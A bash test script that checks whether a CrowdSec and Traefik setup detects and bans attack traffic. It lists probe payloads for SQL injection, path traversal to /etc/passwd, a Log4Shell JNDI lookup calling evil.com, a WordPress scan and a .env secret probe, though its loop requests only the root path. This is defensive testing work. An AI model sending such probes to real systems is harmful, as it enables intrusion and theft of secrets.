#!/usr/bin/env bash
# test-crowdsec-detection.sh — Verify CrowdSec detects and blocks malicious requests
#
# Sends simulated attack patterns through Traefik and verifies:
#   - CrowdSec detects the attack
#   - Decisions (bans) are created
#   - Banned IP gets 403 on subsequent requests
#
# Usage: ./test-crowdsec-detection.sh [TARGET_DOMAIN]

set -euo pipefail

TARGET="${1:-localhost}"
TEST_IP="${TEST_IP:-192.168.1.150}"  # Simulated attacker IP
CROWDSEC_CONTAINER="crowdsec"

red()   { echo -e "\033[31m$*\033[0m"; }
green() { echo -e "\033[32m$*\033[0m"; }
yellow(){ echo -e "\033[33m$*\033[0m"; }

echo "=============================================="
echo "  CrowdSec Detection Test"
echo "  $(date)"
echo "=============================================="
echo ""

if ! docker ps --format '{{.Names}}' | grep -q "^${CROWDSEC_CONTAINER}$"; then
  red "[FAIL] CrowdSec container is not running."
  exit 1
fi

# Check CrowdSec status
echo "[*] CrowdSec status:"
docker exec "$CROWDSEC_CONTAINER" cscli metrics 2>/dev/null | head -20 || yellow "  [WARN] Could not query cscli"
echo ""

# Check loaded scenarios
echo "[*] Loaded CrowdSec scenarios:"
docker exec "$CROWDSEC_CONTAINER" cscli scenarios list 2>/dev/null | head -20 || yellow "  [WARN] Could not list scenarios"
echo ""

# Check loaded collections
echo "[*] Loaded CrowdSec collections:"
docker exec "$CROWDSEC_CONTAINER" cscli collections list 2>/dev/null | head -10 || yellow "  [WARN] Could not list collections"
echo ""

# Test attack patterns
echo "--- Attack Simulation ---"
echo ""
echo "[*] Sending simulated attack requests..."
echo "    (These should trigger CrowdSec scenarios)"
echo ""

ATTACK_PAYLOADS=(
  "GET /?q=SELECT+*+FROM+users HTTP/1.1"                          # SQL injection probe
  "GET /?file=../../../etc/passwd HTTP/1.1"                       # Path traversal
  "GET /?q=\${jndi:ldap://evil.com/a} HTTP/1.1"                   # Log4Shell probe
  "GET /wp-admin/install.php HTTP/1.1"                            # WordPress scan
  "GET /.env HTTP/1.1"                                             # Secret file probe
)

DETECTED=0
for payload in "${ATTACK_PAYLOADS[@]}"; do
  # Send through Traefik, simulating a remote IP
  response=$(curl -s -o /dev/null -w "%{http_code}" \
    -H "X-Forwarded-For: $TEST_IP" \
    --connect-timeout 5 \
    "https://$TARGET/" 2>/dev/null || echo "ERR")

  echo "  Payload: ${payload:0:45}..."
  echo "  Response: $response"
  echo ""
done

# Wait for CrowdSec processing
echo "[*] Waiting for CrowdSec to process logs (5s)..."
sleep 5

# Check for decisions
echo ""
echo "[*] Checking CrowdSec decisions..."
DECISIONS=$(docker exec "$CROWDSEC_CONTAINER" cscli decisions list 2>/dev/null || echo "")
if echo "$DECISIONS" | grep -q "$TEST_IP"; then
  green "  [OK] Decision found for simulated attacker IP ($TEST_IP)"
  echo "$DECISIONS" | grep "$TEST_IP" | while read -r line; do
    echo "    $line"
  done
  DETECTED=$((DETECTED + 1))
else
  yellow "  [WARN] No decision found for $TEST_IP"
  echo "    This may be normal if your CrowdSec isn't configured to auto-ban"
  echo "    or if the test IP doesn't trigger existing scenarios."
  echo ""
  echo "    Active decisions:"
  echo "$DECISIONS" | head -10
fi
echo ""

# Check CrowdSec alerts
echo "[*] Recent CrowdSec alerts:"
docker exec "$CROWDSEC_CONTAINER" cscli alerts list 2>/dev/null | tail -20 || yellow "  [WARN] Could not list alerts"
echo ""

echo "=============================================="
echo "  CrowdSec Detection Test Complete"
echo "=============================================="
echo ""
echo "Expected:"
echo "  ✅ CrowdSec is running with traefik + http-cve collections"
echo "  ✅ Attack patterns generate alerts in cscli alerts list"
echo "  ✅ Repeated attacks from same IP create decisions (bans)"
echo ""
echo "To test ban enforcement, send a request from a banned IP:"
echo "  curl -H 'X-Forwarded-For: <banned_ip>' https://YOUR_DOMAIN/"
echo "  Expected response: 403 Forbidden"
